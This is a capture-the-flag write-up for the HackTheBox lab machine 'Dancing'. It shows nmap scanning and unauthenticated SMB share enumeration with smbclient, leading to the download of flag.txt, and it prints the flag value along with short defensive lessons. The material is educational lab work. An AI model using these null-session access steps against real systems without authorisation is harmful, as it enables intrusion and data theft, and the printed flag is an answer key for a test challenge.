# HTB — Dancing (Very Easy/Windows)

![HTB](https://img.shields.io/badge/HackTheBox-Dancing-9FEF00?style=flat&logo=hackthebox&logoColor=black)
![Difficulty](https://img.shields.io/badge/Difficulty-Very_Easy-brightgreen)
![OS](https://img.shields.io/badge/OS-Windows-blue)
![Status](https://img.shields.io/badge/Status-Pwned-red)
![Techniques](https://img.shields.io/badge/SMB-Enumeration-orange) 
![Tool](https://img.shields.io/badge/smbclient-lightgrey)

## Summary

Dancing is a very easy Windows machine designed to introduce 
SMBClient enumeration. Nmap reveals an SMB service (port 445) 
that allows unauthenticated (null session) enumeration, leading 
to the discovery of sensitive files within a custom share.

**Attack Chain:** Nmap → SMB Enumeration → WorkShares Access → flag.txt    

---

## Reconnaissance

### Port Scan

```bash
nmap -sC -sV -O nmap_dancing 10.129.1.12
```

**Results:**

PORT     STATE SERVICE       VERSION
445/tcp  open  microsoft-ds  //

![Nmap Scan](screenshots/01-nmap-scan.png)

Nmap confirm that the port **445 (SMB)** is open. 
The result also shows that signing is enabled but not required

---

## SMB Enumeration

```bash
smbclient -L 10.129.1.12
# Password: (empty)
```

![SMB Enumeration](screenshots/02-smb-enumeration.png)

We use `smbclient` with the switch `-L` (list) for list all the share available without share any passwords.

**Output:**
- ADMIN$
- C$
- IPC$
- WorkShares

---

## WorkShare Access

```bash
smbclient //10.129.1.12/WorkShares
# Password: (empty)

smb: \> ls
smb: \> cd James.P
smb: \James.P> ls
smb: \James.p> get flag.txt
smb: \James.p> exit
```

![WorkShare](screenshots/03-workShares-access.png)

While searching through the various subdirectories, we found the file `flag.txt` inside the **James.P** folder

---

# Post Exploitation - Flag

```bash
cat flag.txt
# 5f7cb773171f5a930843199901705332
```

![Flag](screenshots/04-flag.png)

---

## Lesson Learned

### Offensive Perspective

- The `Null Session` in SMB allow enumeration share and read file without credentials
- `smbclient` is the standard tool
- In windows, all the share that end whit $ are administrative/hidden

### Difensive Perspective

- Disable the access guest/anonymous in all the share SMB
- Apply the `Least Privilege` principle, only autorized guest can access

---

## Attack Chain Summary

NMAP — port 445 open (SMB)
↓
SMBclient -L — detected share “WorkShares”
↓
Anonymous access — no password required
↓
Browsing directories — flag found in James.P
↓
get flag.txt
↓
FLAG ✅

---

## References

- [SMBclient Man Page](https://www.samba.org/samba/docs/current/man-html/smbclient.1.html)
- [HackTheBox — Dancing](https://app.hackthebox.com/machines/Dancing)
